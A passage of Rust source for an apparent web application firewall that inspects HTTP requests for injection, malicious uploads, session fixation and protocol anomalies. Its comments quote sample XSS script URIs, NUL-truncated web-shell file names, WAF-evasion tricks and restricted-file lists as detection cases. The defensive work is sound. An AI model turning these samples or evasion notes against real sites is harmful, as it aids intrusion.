        let mut scan = Scan::new(limits);
        scan.observer = Some(RefCell::new(observe));
        self.inspect_scan(req, scan)
    }

    /// [`inspect_with`](Self::inspect_with) leaving out what `exclusions` leave out:
    /// each value is scored without the excluded indicators (its other indicators still
    /// count), and a finding that isn't a value's (an upload check, a multipart anomaly)
    /// is dropped when all its indicators are excluded at its location. With `observe`,
    /// as [`inspect_observed`](Self::inspect_observed). [`Inspection::excluded`] tells
    /// which exclusions left something out.
    pub fn inspect_excluding<'a>(
        &self,
        req: &HttpRequest,
        limits: InspectLimits,
        exclusions: &'a [&'a Exclusion],
        observe: Option<&'a mut dyn FnMut(&ValueView<'_>)>,
    ) -> Inspection {
        let mut scan = Scan::new(limits);
        scan.exclusions = exclusions;
        scan.observer = observe.map(RefCell::new);
        let mut out = self.inspect_scan(req, scan);
        out.excluded.sort_unstable();
        out
    }

    fn inspect_scan(&self, req: &HttpRequest, scan: Scan) -> Inspection {
        let mut out = self.inspect_scan_inner(req, &scan);
        if !scan.exclusions.is_empty() {
            // findings that aren't a value's: dropped when everything in them is excluded
            out.findings.retain(|f| {
                f.indicators.is_empty()
                    || !f
                        .indicators
                        .iter()
                        .all(|i| scan.excluded(&f.location, i, f.class))
            });
            out.excluded = (scan.exclusions_used.borrow().iter().enumerate())
                .filter(|(_, u)| **u)
                .map(|(i, _)| i)
                .collect();
        }
        out
    }

    fn inspect_scan_inner(&self, req: &HttpRequest, scan: &Scan) -> Inspection {
        let limits = scan.limits;
        let mut out = Inspection::default();
        let mut push = |f: Option<Finding>| {
            if let Some(f) = f {
                out.findings.push(f);
            }
        };
        let (path, query) = match req.path_and_query.split_once('?') {
            Some((p, q)) => (p, Some(q)),
            None => (req.path_and_query, None),
        };
        push(self.scan_value(scan, "path", path, false));
        let mut names: Vec<String> = Vec::new();
        if let Some(q) = query {
            for (k, v) in form_pairs(q) {
                names.push(decode_name(k).to_ascii_lowercase());
                push(self.scan_value(scan, "query-name", k, true));
                push(self.scan_value(scan, &format!("query:{}", decode_name(k)), v, true));
            }
        }
        for (name, value) in req.headers {
            let n = name.to_ascii_lowercase();
            match n.as_str() {
                "user-agent" | "referer" | "x-forwarded-host" | "x-original-url"
                | "x-rewrite-url"
                // applications log and reflect these (second-order SQLi, stored XSS)
                | "x-forwarded-for" | "x-real-ip" | "true-client-ip" | "x-client-ip"
                | "forwarded" | "origin" => {
                    push(self.scan_value(scan, &format!("header:{n}"), value, false))
                }
                "cookie" => {
                    for part in value.split(';') {
                        let (k, v) = part.split_once('=').unwrap_or(("", part));
                        // names too, as for query parameters: `java.lang.Runtime=x`
                        if !k.trim().is_empty() {
                            push(self.scan_value(scan, "cookie-name", k.trim(), true));
                        }
                        push(self.scan_value(scan, &format!("cookie:{}", k.trim()), v.trim(), true));
                    }
                }
                // the file name of a raw upload (XHR uploaders, `PUT` with a name header):
                // the checks of a multipart part's file name
                "x-filename" | "x_filename" | "x.filename" | "x-file-name" => {
                    let location = format!("header:{n}");
                    push(self.scan_value(scan, &location, value, false));
                    let found = self.file_name_indicators(value);
                    let score: f64 = found.iter().map(|(_, w)| w).sum::<f64>().min(10.0);
                    push((score >= self.min_score).then(|| Finding {
                        class: MaliciousUpload,
                        score,
                        location,
                        indicators: found.into_iter().map(|(n, _)| n).collect(),
                        sample: truncate(value, SAMPLE_BYTES).to_string(),
                    }));
                }
                _ => push(self.inspect_value_filtered(scan, &format!("header:{n}"), value, false, true)),
            }
        }
        if !req.body.is_empty() {
            let ct = req.content_type.unwrap_or("").to_ascii_lowercase();
            let multipart = ct
                .starts_with("multipart/")
                .then(|| req.content_type.and_then(multipart::boundary))
                .flatten()
                .and_then(|b| self.inspect_multipart(scan, req.body, &b, &mut names));
            match multipart {
                Some(found) => out.findings.extend(found),
                None => {
                    let (parameters, inspected) =
                        self.inspect_body(scan, req.body, &ct, &mut names, &mut out.findings);
                    if inspected < req.body.len() {
                        if parameters {
                            // the rest may hold any parameter: flagged, not skipped
                            scan.body_limit(BodyLimit::Body);
                        } else if multipart::is_binary(req.body)
                            && !out.findings.iter().any(|f| f.class == MaliciousUpload)
                        {
                            // a raw file upload (`PUT` of an image, a PDF, an archive):
                            // applications store it rather than parse parameters from it, so
                            // the rest isn't flagged, but it is checked whole for server code
                            if let Some(indicator) = multipart::embedded_code(req.body) {
                                out.findings.push(Finding {
                                    class: MaliciousUpload,
                                    score: 8.0,
                                    location: "body".to_string(),
                                    indicators: vec![indicator],
                                    sample: String::new(),
                                });
                            }
                        }
                    }
                }
            }
        }
        if let Some(f) = self.session_fixation(&names, req.headers) {
            out.findings.push(f);
        }
        if scan.too_deep.get() {
            out.findings.push(Finding {
                class: ProtocolViolation,
                score: 7.0,
                location: "body".to_string(),
                indicators: vec!["json_too_deep"],
                sample: format!("JSON nested deeper than {MAX_JSON_DEPTH}"),
            });
        }
        if limits.flag_oversize {
            if let Some(why) = scan.oversize_body.get() {
                let sample = match why {
                    BodyLimit::Body => format!("body longer than {} bytes", limits.max_body_len),
                    BodyLimit::Fields => format!(
                        "multipart fields and names longer than {} bytes",
                        limits.max_body_len
                    ),
                    BodyLimit::Parts => format!(
                        "more than {} multipart fields or {} parts",
                        multipart::MAX_FIELDS,
                        multipart::MAX_PARTS
                    ),
                    BodyLimit::PartHeaders => format!(
                        "multipart part headers longer than {} bytes",
                        multipart::MAX_HEADER_BYTES
                    ),
                };
                out.findings.push(Finding {
                    class: ProtocolViolation,
                    score: 7.0,
                    location: "body".to_string(),
                    indicators: vec!["inspection_limit"],
                    sample,
                });
            }
            if let Some(location) = scan.oversize_value.take() {
                // at the value's location, so `exclude_params` can scope it
                out.findings.push(Finding {
                    class: ProtocolViolation,
                    score: 7.0,
                    location,
                    indicators: vec!["inspection_limit"],
                    sample: format!("value longer than {} bytes", limits.max_value_len),
                });
            }
        }
        if scan.limited.get() {
            out.findings.push(Finding {
                class: ProtocolViolation,
                score: 7.0,
                location: "request".to_string(),
                indicators: vec!["inspection_limit"],
                sample: format!("more than {MAX_VALUES} values"),
            });
        }
        out
    }

    /// A body that is not multipart: decoded to text the way the application reads it
    /// (byte-order mark, declared charset, UTF-16 / UTF-32), then parsed by its shape as
    /// well as its declared type. The client picks the type, and many frameworks parse
    /// JSON or form bodies whatever it says (Go's `json.NewDecoder(r.Body)`, PHP's
    /// `json_decode(file_get_contents('php://input'))` or `parse_str` and Flask's
    /// `get_json(force=True)` don't look at it), so an attacker sends JSON as `text/plain`
    /// or a form as `application/json` to get past a WAF that trusts the header. So:
    /// - a body that starts like a JSON object or array and parses is walked as JSON,
    ///   whatever its type (a declared JSON body is always tried as JSON);
    /// - a text body that starts like a form (`name=…`) is read as form fields too, in
    ///   addition to the whole body as one value;
    /// - binary content under a type that isn't text (a raw upload) is only searched for
    ///   server code.
    ///
    /// Returns whether the body is parameters rather than a file (see [`is_parameters`]),
    /// read from its first `max_body_len` bytes, and how many bytes were inspected:
    /// parameters up to `max_body_len`, a file up to `max_file_len` (and no further than a
    /// value, `max_value_len`).
    fn inspect_body(
        &self,
        scan: &Scan,
        whole: &[u8],
        ct: &str,
        names: &mut Vec<String>,
        out: &mut Vec<Finding>,
    ) -> (bool, usize) {
        let limits = scan.limits;
        let mut raw = &whole[..whole.len().min(limits.max_body_len)];
        let mut body = body::decode(raw, ct);
        let parameters = is_parameters(ct, &body, raw);
        if !parameters {
            // file content has a budget of its own
            let file = &whole[..whole
                .len()
                .min(limits.max_file_len.min(limits.max_value_len))];
            if file.len() != raw.len() {
                raw = file;
                body = body::decode(raw, ct);
            }
        }
        if let Some((indicator, score)) = body.anomaly {
            let charset = body::charset(ct).unwrap_or_default();
            out.push(Finding {
                class: ProtocolViolation,
                score,
                location: "body".to_string(),
                indicators: vec![indicator],
                sample: truncate(&charset, SAMPLE_BYTES).to_string(),
            });
        }
        // value limits apply to the bytes received, not to their (longer) decoded text
        scan.expansion.set(match body.text {
            Cow::Borrowed(_) => 1,
            Cow::Owned(_) => 3,
        });
        let text = body.text.as_ref();
        let lead = text.trim_start();
        let json_like = lead.starts_with('{') || lead.starts_with('[');
        if ct.starts_with("application/x-www-form-urlencoded") {
            self.inspect_form(scan, text, names, out);
            if json_like {
                // JSON sent as a form: an application that parses the body as JSON reads it so
                self.inspect_json(scan, text, names, out);
            }
        } else if ct.contains("json") {
            if !self.inspect_json(scan, text, names, out) {
                out.extend(self.scan_value(scan, "body", text, false));
                if form_like(lead) {
                    self.inspect_form(scan, text, names, out);
                }
            }
        } else if ct.contains("xml") || ct.starts_with("multipart/") || ct.starts_with("text/") {
            if !(json_like && self.inspect_json(scan, text, names, out)) {
                out.extend(self.scan_value(scan, "body", text, false));
                if form_like(lead) {
                    self.inspect_form(scan, text, names, out);
                }
            }
        } else if !body.transcoded && !json_like && multipart::is_binary(raw) {
            // a raw file upload (`PUT /shell.php`): only server code hidden in it
            if let Some(indicator) = multipart::embedded_code(raw) {
                out.push(Finding {
                    class: MaliciousUpload,
                    score: 8.0,
                    location: "body".to_string(),
                    indicators: vec![indicator],
                    sample: String::new(),
                });
            }
        } else if json_like {
            if !self.inspect_json(scan, text, names, out) {
                out.extend(self.scan_value(scan, "body", text, false));
            }
        } else if form_like(lead) {
            // a form under another type: inspected as one, as `parse_str` reads it
            self.inspect_form(scan, text, names, out);
        } else {
            out.extend(self.scan_value(scan, "body", text, false));
        }
        // An XML document's attribute values and text, each as the value the application
        // reads after parsing it (the whole document was inspected above as well).
        if lead.starts_with('<') && (ct.contains("xml") || lead.starts_with("<?xml")) {
            self.inspect_xml(scan, text, out);
        }
        scan.expansion.set(1);
        (parameters, raw.len())
    }

    /// Every attribute value of an XML document at `body:<attribute name>`, and every
    /// text at `body:<element name>` (as a form field is at `body:<field>`), each inspected
    /// once per name and value in a request.
    fn inspect_xml(&self, scan: &Scan, text: &str, out: &mut Vec<Finding>) {
        crate::xml::values(text, |name, value| {
            if scan.limited.get() {
                return;
            }
            let location = match truncate(name, 64) {
                "" => "body".to_string(),
                n => format!("body:{n}"),
            };
            let h = self.hasher.hash_one((2u8, &location, value));
            if scan.clean_values.borrow().contains(&h) {
                return;
            }
            match self.scan_value(scan, &location, value, false) {
                Some(f) => out.push(f),
                None => {
                    scan.clean_values.borrow_mut().insert(h);
                }
            }
        });
    }

    /// The upload checks of a file name (a multipart part's, or an upload header's):
    /// server scripts, double extensions, traversal, NUL, server config and session files,
    /// and files a site never accepts by upload (`wp-config.php`, `.bashrc`, `config.yml`).
    fn file_name_indicators(&self, name: &str) -> Vec<(&'static str, f64)> {
        let mut found = multipart::filename_indicators(name);
        let stored = format!("/{}", multipart::normalize_filename(name));
        // the whole name, or up to an extension: `.boto` and `.boto.bak`, not `a.botox.jpg`
        if self.lexicons.restricted_name(&stored) {
            found.push(("upload_restricted_file", 7.0));
        }
        found
    }

    /// `name=value&…` pairs: names (also collected for session-fixation detection) and
    /// values, with `+` as a space.
    fn inspect_form(
        &self,
        scan: &Scan,
        text: &str,
        names: &mut Vec<String>,
        out: &mut Vec<Finding>,
    ) {
        for (k, v) in form_pairs(text) {
            names.push(decode_name(k).to_ascii_lowercase());
            out.extend(self.scan_value(scan, "body-name", k, true));
            out.extend(self.scan_value(scan, &format!("body:{}", decode_name(k)), v, true));
        }
    }

    /// Walks `text` as JSON, collecting top-level keys for session-fixation detection.
    /// `false` if it doesn't parse.
    fn inspect_json(
        &self,
        scan: &Scan,
        text: &str,
        names: &mut Vec<String>,
        out: &mut Vec<Finding>,
    ) -> bool {
        match serde_json::from_str::<serde_json::Value>(text) {
            Ok(v) => {
                if let Some(m) = v.as_object() {
                    names.extend(m.keys().take(1000).map(|k| k.to_ascii_lowercase()));
                }
                self.walk_json(scan, &v, "json", out, 0);
                true
            }
            Err(_) => false,
        }
    }

    /// Inspects a multipart body part by part: field names, file names (upload checks),
    /// text content per field (JSON parts walked), binary files only for embedded
    /// server code, plus structural evasions. `None` if the body doesn't parse.
    fn inspect_multipart(
        &self,
        scan: &Scan,
        body: &[u8],
        boundary: &str,
        names: &mut Vec<String>,
    ) -> Option<Vec<Finding>> {
        let mut parts = multipart::parse(body, boundary)?;
        let mut out = Vec::new();
        let finding = |class, location: String, inds: Vec<(&'static str, f64)>, sample: &str| {
            let score: f64 = inds.iter().map(|(_, w)| w).sum::<f64>().min(10.0);
            (score >= self.min_score).then(|| Finding {
                class,
                score,
                location,
                indicators: inds.into_iter().map(|(n, _)| n).collect(),
                sample: truncate(sample, SAMPLE_BYTES).to_string(),
            })
        };
        let mut field_bytes = 0usize;
        // names inspected clean: an upload of many files repeats one (`photos[]`)
        let mut clean_names: HashSet<String> = HashSet::new();
        for p in parts.by_ref() {
            let is_file = p.is_file();
            // Fields count against the body budget, and so do every part's name and file
            // names (header data the application reads; they cost as much to inspect as
            // field content). File content doesn't. Past the budget, the remaining parts
            // are not inspected and the request is oversize.
            field_bytes += p.name.len()
                + p.filename.as_ref().map_or(0, String::len)
                + p.alt_filename.as_ref().map_or(0, String::len);
            if !is_file {
                field_bytes += p.body.len();
            }
            if field_bytes > scan.limits.max_body_len {
                scan.body_limit(BodyLimit::Fields);
                break;
            }
            let field = truncate(&p.name, 64);
            names.push(field.to_ascii_lowercase());
            if !clean_names.contains(&p.name) {
                match self.scan_value(scan, "body-name", &p.name, false) {
                    Some(f) => out.push(f),
                    None => {
                        clean_names.insert(p.name.clone());
                    }
                }
            }
            // `filename*` is preferred, but a server may store `filename`: check both (an
            // empty one makes the part a field, but the other may still name a file)
            let file_names: Vec<&String> = p
                .filename
                .iter()
                .chain(p.alt_filename.iter())
                .filter(|f| !f.is_empty())
                .collect();
            let mut inds: Vec<(&'static str, f64)> = Vec::new();
            for name in &file_names {
                out.extend(self.scan_value(scan, &format!("filename:{field}"), name, false));
                for f in self.file_name_indicators(name) {
                    if !inds.iter().any(|(n, _)| *n == f.0) {
                        inds.push(f);
                    }
                }
            }
            if is_file {
                if multipart::is_binary(p.body) {
                    if let Some(n) = multipart::embedded_code(p.body) {
                        inds.push((n, 8.0));
                    }
                } else {
                    out.extend(self.scan_file_text(scan, &format!("body:{field}"), p.body));
                }
            } else {
                // a field: its text as the application reads it (the bytes, so limits are
                // on raw bytes even when invalid UTF-8 makes the text longer)
                let text = String::from_utf8_lossy(p.body);
                scan.expansion.set(match text {
                    Cow::Borrowed(_) => 1,
                    Cow::Owned(_) => 3,
                });
                let json = p
                    .content_type
                    .as_deref()
                    .is_some_and(|c| c.contains("json"))
                    .then(|| serde_json::from_slice::<serde_json::Value>(p.body).ok())
                    .flatten();
                match json {
                    Some(v) => self.walk_json(scan, &v, &format!("json.{field}"), &mut out, 0),
                    None => {
                        out.extend(self.scan_value(scan, &format!("body:{field}"), &text, false))
                    }
                }
                scan.expansion.set(1);
            }
            if !file_names.is_empty() {
                let shown = file_names
                    .iter()
                    .map(|f| f.as_str())
                    .collect::<Vec<_>>()
                    .join(" / ");
                out.extend(finding(
                    MaliciousUpload,
                    format!("filename:{field}"),
                    inds,
                    &shown,
                ));
            }
        }
        if parts.truncated {
            scan.body_limit(BodyLimit::Parts);
        }
        if parts.headers_cut {
            scan.body_limit(BodyLimit::PartHeaders);
        }
        let mut found: Vec<Finding> = finding(
            ProtocolViolation,
            "multipart".to_string(),
            parts.anomalies.clone(),
            "",
        )
        .into_iter()
        .collect();
        found.extend(out);
        Some(found)
    }

    /// A session-id parameter is how an attacker plants a known session on a victim
    /// (session fixation): a link the victim follows, a form the attacker's page submits
    /// or a frame it loads, carrying an id the attacker knows. Legitimate URL-rewritten
    /// sessions come from links on the same site, so the request is flagged only without
    /// a Referer or with one from another site, and only when it may be such a
    /// navigation.
    ///
    /// Not a navigation: a request the browser marks as fetched by a page's script or as
    /// a subresource (`Sec-Fetch-Mode` `cors`, `no-cors` or `same-origin` with a
    /// `Sec-Fetch-Dest` that never renders a document: analytics beacons, API calls,
    /// pixels carrying the page's own `sessionId`). Who controls what:
    /// - The attacker chooses the URL, a form's body, and how the victim's browser loads
    ///   it. The victim's browser sets the `Sec-Fetch-*` headers to what it is doing; no
    ///   page can set, change or remove them (forbidden `Sec-` headers), so for a link,
    ///   a form or a frame they say `navigate` and the request stays flagged. A browser
    ///   that sends no fetch metadata (before 2020–2023) is treated as navigating: the
    ///   rule as it was.
    /// - Anyone sending a request directly can set any header, but that plants nothing:
    ///   fixation needs the victim's browser to carry the id.
    /// - An attacker who picks a subresource on purpose (`<img>`, `fetch`) gets a
    ///   response that is never rendered (no URL-rewritten links to follow on), and a
    ///   session cookie set in reply to a cross-site subresource is dropped when it is
    ///   SameSite Lax (the default in Chromium) or Strict, partitioned by Firefox and
    ///   blocked by Safari. Not flagged any more: an application that adopts a session id
    ///   from a parameter and issues its session cookie `SameSite=None`, in a browser that
    ///   still accepts third-party cookies.
    fn session_fixation(&self, names: &[String], headers: &[(String, String)]) -> Option<Finding> {
        // fetch destinations that never render a document (not `document`, `iframe`,
        // `frame`, `embed`, `object`, `fencedframe`, nor one added later)
        const SUBRESOURCE: &[&str] = &[
            "empty", "image", "script", "style", "font", "audio", "video", "track", "manifest",
            "report",
        ];
        let name = names.iter().find(|n| self.session_names.is_match(n))?;
        let header = |h: &str| {
            headers
                .iter()
                .find(|(k, _)| k.eq_ignore_ascii_case(h))
                .map(|(_, v)| v.trim().to_ascii_lowercase())
        };
        let mode = header("sec-fetch-mode").unwrap_or_default();
        let dest = header("sec-fetch-dest").unwrap_or_default();
        if matches!(mode.as_str(), "cors" | "no-cors" | "same-origin")
            && SUBRESOURCE.contains(&dest.as_str())
        {
            return None;
        }
        let host = header("host").unwrap_or_default();
        let host = host.split(':').next().unwrap_or("");
        let indicator = match header("referer") {
            None => "session_id_parameter_without_referer",
            Some(r) => {
                let referer_host = r
                    .split_once("://")
                    .map(|(_, rest)| rest.split(['/', '?', '#']).next().unwrap_or(""))
                    .unwrap_or("");
                let referer_host = referer_host.rsplit('@').next().unwrap_or("");
                let referer_host = referer_host.split(':').next().unwrap_or("");
                if host.is_empty() || referer_host.ends_with(host) {
                    return None;
                }
                "session_id_parameter_foreign_referer"
            }
        };
        Some(Finding {
            class: SessionFixation,
            score: 8.0,
            location: format!("param-name:{name}"),
            indicators: vec![indicator],
            sample: name.clone(),
        })
    }

    fn walk_json(
        &self,
        scan: &Scan,
        v: &serde_json::Value,
        path: &str,
        out: &mut Vec<Finding>,
        depth: usize,
    ) {
        // Every string and key is walked until the request's value budget (MAX_VALUES)
        // runs out; a per-level cap used to skip item 1 001 onwards silently.
        if depth > MAX_JSON_DEPTH {
            scan.too_deep.set(true);
            return;
        }
        let scalar = |x: &serde_json::Value| {
            matches!(
                x,
                serde_json::Value::Number(_) | serde_json::Value::Bool(_) | serde_json::Value::Null
            )
        };
        match v {
            serde_json::Value::String(s) => self.scan_json_string(scan, path, s, out),
            serde_json::Value::Array(a) => {
                for (i, x) in a.iter().enumerate() {
                    if scan.limited.get() {
                        break;
                    }
                    if !scalar(x) {
                        self.walk_json(scan, x, &format!("{path}[{i}]"), out, depth + 1);
                    }
                }
            }
            serde_json::Value::Object(m) => {
                for (k, x) in m {
                    if scan.limited.get() {
                        break;
                    }
                    self.scan_json_string(scan, &format!("{path}-key"), k, out);
                    if !scalar(x) {
                        self.walk_json(scan, x, &format!("{path}.{k}"), out, depth + 1);
                    }
                }
            }
            _ => {}
        }
    }
}

/// Long and made of many different characters: the shape that makes the combined
/// indicator automaton slow (prose of the same length uses far fewer characters).
impl Inspector {
    /// One JSON key or string value, inspected once per request (see `Scan::clean_values`).
    fn scan_json_string(&self, scan: &Scan, location: &str, s: &str, out: &mut Vec<Finding>) {
        // keys and values are told apart: a line break is read differently in a key
        // (one line) than in a value (free text), see `crlf.rs`
        let h = self.hasher.hash_one((location.ends_with("-key"), s));
        if scan.clean_values.borrow().contains(&h) {
            return;
        }
        match self.scan_value(scan, location, s, false) {
            Some(f) => out.push(f),
            None => {
                scan.clean_values.borrow_mut().insert(h);
            }
        }
    }
}

/// A value that is one file path and nothing else: no whitespace, starting like an
/// absolute, home, relative or drive path, or a `file:` URL.
fn path_value(v: &str) -> bool {
    let v = v.trim();
    let b = v.as_bytes();
    v.len() >= 4
        && !v.chars().any(char::is_whitespace)
        && (v.starts_with('/')
            || v.starts_with('\\')
            || v.starts_with("~/")
            || v.starts_with("./")
            || v.starts_with("../")
            || v.starts_with('.')
            || v.starts_with("file:")
            || (b[0].is_ascii_alphabetic() && b[1] == b':' && matches!(b[2], b'/' | b'\\')))
}

/// Whether the first NUL in `v` (decoded) ends what reads as a file name or path: the part
/// a C-level file API keeps when it stops at the NUL (`shell.php` of `shell.php\0.jpg`,
/// `../x` of `../x\0`), the only thing a NUL does in a JSON string that other indicators
/// don't see. That part is at most 4 096 bytes (`PATH_MAX`), has a `.`, `/` or `\` in it (a
/// name with an extension, or a path), and holds no control characters, `<` `>` `"` `|`
/// (which a Windows file name can't hold), `;` or backtick. Binary data sent as a JSON
/// string and bot-manager sensor strings (`2;0;…`, random punctuation with a `%00` by
/// chance) have a NUL after other text.
fn nul_ends_a_path(v: &str) -> bool {
    let Some(end) = v.find('\0') else {
        return false;
    };
    let before = &v[..end];
    !before.is_empty()
        && before.len() <= 4096
        && before.contains(['.', '/', '\\'])
        && !before
            .chars()
            .any(|c| c.is_control() || matches!(c, '<' | '>' | '"' | '|' | ';' | '`'))
}

/// Whether control characters (other than white space, which `v`, decoded, holds as
/// spaces) come before the first NUL in `v`: binary data (a gzip header read as a form
/// field's name, a cookie of raw bytes), not a path that the NUL cuts short, since no file
/// an attacker wants to reach has a control character in its name.
fn nul_in_binary(v: &str) -> bool {
    v.find('\0')
        .is_some_and(|end| v[..end].chars().any(char::is_control))
}

fn diverse(v: &str) -> bool {
    if v.len() < 256 {
        return false;
    }
    let mut seen = [false; 256];
    let mut distinct = 0;
    for b in v.bytes() {
        if !seen[b as usize] {
            seen[b as usize] = true;
            distinct += 1;
            if distinct >= 40 {
                return true;
            }
        }
    }
    false
}

/// Longest [`Finding::sample`]: the decoded value is cut to this many bytes (on a character
/// boundary, without a marker), so a sample of nearly this length may end mid-value.
pub const SAMPLE_BYTES: usize = 160;

fn truncate(s: &str, max: usize) -> &str {
    if s.len() <= max {
        return s;
    }
    &s[..floor_char(s, max)]
}

/// Whether a body that is not multipart is parameters rather than a file, as
/// [`Inspector::inspect_body`] reads it (`body` decoded from `raw`): a form, JSON, XML or
/// multipart body by its declared type, or any body whose content reads as JSON or as a
/// form. Binary content, plain text and CSV under any other type are files.
fn is_parameters(ct: &str, body: &body::BodyText, raw: &[u8]) -> bool {
    let lead = body.text.trim_start();
    let json_like = lead.starts_with('{') || lead.starts_with('[');
    if ct.starts_with("application/x-www-form-urlencoded") || ct.contains("json") {
        true
    } else if ct.contains("xml") || ct.starts_with("multipart/") || ct.starts_with("text/") {
        !ct.starts_with("text/") || json_like || form_like(lead)
    } else if !body.transcoded && !json_like && multipart::is_binary(raw) {
        false
    } else {
        json_like || form_like(lead)
    }
}

/// Text that reads as `application/x-www-form-urlencoded`: it starts with a parameter
/// name and `=` (`a=1&b=2`, `user[name]=x`), as PHP's `parse_str` would read it.
fn form_like(t: &str) -> bool {
    let b = t.as_bytes();
    match b.iter().take(257).position(|&c| c == b'=') {
        Some(n) if n > 0 => b[..n]
            .iter()
            .all(|&c| c.is_ascii_alphanumeric() || b"_-.[]%+*~:".contains(&c)),
        _ => false,
    }
}

/// `s` cut into windows of at most `WINDOW` bytes. Neighbouring windows share at least
/// `OVERLAP` bytes, so a payload of up to `OVERLAP` bytes is whole in one of them wherever
/// it sits; a later window starts after a whitespace in the `WORD_SLACK` bytes before that
/// when there is one, so it begins at a word rather than in the middle of one.
fn windows(s: &str) -> Vec<&str> {
    if s.len() <= WINDOW {
        return vec![s];
    }
    let mut out = Vec::new();
    let mut start = 0;
    loop {
        let end = floor_char(s, (start + WINDOW).min(s.len()));
        out.push(&s[start..end]);
        if end >= s.len() {
            return out;
        }
        // Searched backwards from `end - OVERLAP`, so the overlap can only grow: searched
        // forwards, a whitespace placed at the end of a window made the overlap 0 bytes,
        // and a payload split there was in neither window whole.
        let latest = floor_char(s, end - OVERLAP);
        let earliest = floor_char(s, latest - WORD_SLACK);
        start = s[earliest..latest]
            .char_indices()
            .rev()
            .find(|(_, c)| c.is_whitespace())
            .map_or(latest, |(i, c)| earliest + i + c.len_utf8());
    }
}

/// A Markdown table row: starts and ends with `|`, with at least two cells and no other
/// shell separator.
fn is_table_row(v: &str) -> bool {
    let t = v.trim();
    t.len() >= 3
        && t.starts_with('|')
        && t.ends_with('|')
        && t.matches('|').count() >= 3
        && !t.contains([';', '&', '`', '$', '\n'])
}

/// Whether every script URI in `v` (decoded, lower-cased) whose script starts with a name
/// is `javascript:void` of a number or a plain string (`void(0)`, `void 0`, `void('0')`)
/// that nothing extends into more code. A browser runs a `javascript:` URI's whole text as
/// one script, and these leave it inert:
/// - the end of the value, or `;` (the statement ends);
/// - `&name=`, the next parameter of a value that holds parameters (an analytics cookie
///   recording the clicked link): as script, `void(0)&name=…` assigns to an expression,
///   a syntax error, so nothing runs whatever follows;
/// - a bracket that nothing opened (`void(0);}&…`): a syntax error as well;
/// - a quote right after `void(0)` (the end of an HTML attribute): a string after an
///   expression is a syntax error too;
/// - after `;`, the quote that opened the URI (`"destination":"javascript:void(0);"`, a
///   JSON string; `href='javascript:void(0);'`), then the end or what can follow a
///   string there (`,` `}` `]` `)` `>` `/` `&` `;` or white space): the string, and with
///   it the URI, ends at that quote, so its script is `void(0);` alone.
///
/// Anything else is code: `void(0);alert(1)`, `void(alert(1))`, `void(0)&alert(1)`,
/// `void(0)||x()`, a line break, comment or `,` before more script, `void(0);'…'` (a
/// string result replaces the page) unless that quote closes one that opened the URI,
/// and every `vbscript:` call.
fn inert_script_uris(v: &str) -> bool {
    let mut inert = false;
    for (i, _) in v.match_indices("script") {
        let vb = v[..i].ends_with("vb");
        if !vb && !v[..i].ends_with("java") {
            continue;
        }
        let Some(script) = v[i + "script".len()..].trim_start().strip_prefix(':') else {
            continue;
        };
        let script = script.trim_start();
        // a script that doesn't start with a name (`javascript:;`) calls nothing here
        let named = script
            .chars()
            .next()
            .is_some_and(|c| c.is_alphanumeric() || !c.is_ascii() || "_.[]$".contains(c));
        if !named {
            continue;
        }
        // the quote right before the scheme, if one opened the URI
        let opener = v[..i - if vb { 2 } else { 4 }]
            .chars()
            .next_back()
            .filter(|c| matches!(c, '"' | '\''));
        if vb || !void_literal_then_nothing(script, opener) {
            return false;
        }
        inert = true;
    }
    inert
}

/// `void(0)`, `void 0` (any number), `void('0')` (a string without quotes, backslashes or
/// line breaks in it) followed by what can't make it run code (see [`inert_script_uris`]).
/// `opener` is the quote that opened the URI, if one did.
fn void_literal_then_nothing(script: &str, opener: Option<char>) -> bool {
    let digits = |s: &str| s.len() - s.trim_start_matches(|c: char| c.is_ascii_digit()).len();
    // a string literal: its length with both quotes, 0 if `s` doesn't start with one
    let string = |s: &str| {
        let Some(q) = s.chars().next().filter(|c| matches!(c, '"' | '\'')) else {
            return 0;
        };
        match s[1..].find([q, '\\', '\n', '\r']) {
            Some(end) if s[1 + end..].starts_with(q) => end + 2,
            _ => 0,
        }
    };
    let Some(r) = script.strip_prefix("void") else {
        return false;
    };
    let rest = if let Some(inner) = r.trim_start().strip_prefix('(') {
        let inner = inner.trim_start();
        let n = digits(inner).max(string(inner));
        match inner[n..].trim_start().strip_prefix(')') {
            Some(rest) if n > 0 => rest,
            _ => return false,
        }
    } else if r.starts_with(char::is_whitespace) {
        let operand = r.trim_start();
        match digits(operand) {
            0 => return false,
            n => &operand[n..],
        }
    } else {
        return false;
    };
    if rest.starts_with(['"', '\'']) {
        return true;
    }
    let mut rest = rest.trim_start();
    while let Some(r) = rest.strip_prefix(';') {
        rest = r.trim_start();
    }
    // the end, or a bracket that nothing opened (`void(0);}`): a syntax error
    if rest.is_empty() || rest.starts_with([')', ']', '}']) {
        return true;
    }
    // the quote that opened the URI closes it, and the value goes on as a JSON document,
    // an HTML tag or parameters would
    if let Some(after) = opener.and_then(|q| rest.strip_prefix(q)) {
        return after.is_empty()
            || after.starts_with(char::is_whitespace)
            || after.starts_with([',', '}', ']', ')', '>', '/', '&', ';']);
    }
    // `&name=` (not `==`, not `=>`): an assignment to `void(0)&name`
    let Some(param) = rest.strip_prefix('&') else {
        return false;
    };
    let name = param.len()
        - param
            .trim_start_matches(|c: char| c.is_ascii_alphanumeric() || "_$.-[]".contains(c))
            .len();
    name > 0 && param[name..].starts_with('=') && !param[name + 1..].starts_with(['=', '>'])
}

/// SVG elements that draw shapes and text, group and name them, or paint them with
/// gradients, clips and masks: none runs script, loads a resource or navigates. `use`
/// draws a copy of another element: of one in the same document when its `href` is a
/// fragment (`<use href="#icon">`, an icon sprite), the only `href` an inert drawing has.
/// Not in it: `a`, `image`, `foreignobject`, `script`, `style`, the animation elements
/// (`set`, `animate`…, which can set an attribute to a script URI), `feimage`.
const SVG_DRAWING: &[&str] = &[
    "svg",
    "g",
    "defs",
    "symbol",
    "use",
    "title",
    "desc",
    "path",
    "rect",
    "circle",
    "ellipse",
    "line",
    "polyline",
    "polygon",
    "text",
    "tspan",
    "lineargradient",
    "radialgradient",
    "stop",
    "clippath",
    "mask",
];

/// Attributes that load, link or submit (`xlink:href` included).
const LOADING_ATTRIBUTES: &[&str] = &[
    "href",
    "src",
    "srcdoc",
    "srcset",
    "action",
    "formaction",
    "background",
    "lowsrc",
    "dynsrc",
    "data",
];

/// Whether `v` (decoded, lower-cased) is an SVG of shapes alone: it has an `<svg` tag,
/// every tag in it, opening or closing, wherever it stands (in a comment or CDATA too, as
/// HTML outside SVG would read those) is one of [`SVG_DRAWING`], and nothing in it is an
